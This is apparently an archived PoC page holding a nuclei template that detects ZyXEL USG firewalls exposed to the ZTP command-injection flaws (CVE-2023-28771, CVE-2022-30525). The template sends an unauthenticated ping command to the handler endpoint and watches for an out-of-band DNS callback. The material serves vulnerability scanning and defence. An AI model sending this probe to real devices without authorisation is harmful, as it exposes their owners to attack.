---
title: 'unauth-ztp-ping: Unauthenticated ZyXEL USG ZTP - Detect'
cve: ''
severity: 高危
type: ''
vendor: zyxel
product: ZyXEL USG ZTP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zyxel/unauth-ztp-ping.yaml
biupoc_url: https://poc.biu.life/ti/-bfl8q7aivoBBF1ntLe3tp1gs3yt47z8FCZI7yqIJian7YGWo2rUwNdX8H0t8zjkHcw0LRDlJJO72-oXrzxjfCbY3uYoMR3sTWcsyQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zyxel/unauth-ztp-ping.yaml
- https://cve.imfht.com/poc_detail/6db7be3e0344715f13dc59f5981cb4abc4c21cc8?lang=en
- https://www.rapid7.com/db/modules/exploit/linux/http/zyxel_ztp_rce/
- https://www.rapid7.com/blog/post/2022/05/12/cve-2022-30525-fixed-zyxel-firewall-unauthenticated-remote-command-injection/
- https://cve.imfht.com/detail/CVE-2023-28771?lang=en
---

# unauth-ztp-ping: Unauthenticated ZyXEL USG ZTP - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-bfl8q7aivoBBF1ntLe3tp1gs3yt47z8FCZI7yqIJian7YGWo2rUwNdX8H0t8zjkHcw0LRDlJJO72-oXrzxjfCbY3uYoMR3sTWcsyQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZyXEL USG ZTP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Make a ZyXEL USG with ZTP support, pre CVE-2023-28771 patch, do a DNS lookup by asking it to make an ICMP request.This template can be used to detect hosts potentially vulnerable to CVE-2023-28771, CVE-2022-30525, and other issues, without actually exploiting the vulnerability.

## PoC

```yaml
id: unauth-ztp-ping

info:
  name: Unauthenticated ZyXEL USG ZTP - Detect
  author: dmartyn
  severity: high
  description: |
    Make a ZyXEL USG with ZTP support, pre CVE-2023-28771 patch, do a DNS lookup by asking it to make an ICMP request.
    This template can be used to detect hosts potentially vulnerable to CVE-2023-28771, CVE-2022-30525, and other issues, without actually exploiting the vulnerability.
  reference:
    - https://www.fullspectrum.dev/the-hunt-for-cve-2023-28771-friends-part-2-fingerprinting-handler/
    - https://www.zyxel.com/global/en/support/security-advisories/zyxel-security-advisory-for-remote-command-injection-vulnerability-of-firewalls
  classification:
    cpe: cpe:2.3:o:zyxel:usg1000_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: zyxel
    product: usg1000_firmware
    shodan-query: title:"USG FLEX"
  tags: misconfig,unauth,zyxel,ztp,rce,oast,vuln

http:
  - raw:
      - |
        POST /ztp/cgi-bin/handler HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"command":"ping","dest":"{{interactsh-url}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - "message"
          - "result"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100856b1d46542bb42789dc622501a62e63c7fb80ab7ea92a8e7988e0fc97caea200220753f3a6e310e8501cb34368a4f76680f46fdf1881527979cf06970b8c604fec6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauth-ztp-ping-unauthenticated-zyxel-usg-ztp-detect.yaml`](../../pocs/2025/2025_unauth-ztp-ping-unauthenticated-zyxel-usg-ztp-detect.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zyxel/unauth-ztp-ping.yaml
- https://cve.imfht.com/poc_detail/6db7be3e0344715f13dc59f5981cb4abc4c21cc8?lang=en
- https://www.rapid7.com/db/modules/exploit/linux/http/zyxel_ztp_rce/
- https://www.rapid7.com/blog/post/2022/05/12/cve-2022-30525-fixed-zyxel-firewall-unauthenticated-remote-command-injection/
- https://cve.imfht.com/detail/CVE-2023-28771?lang=en
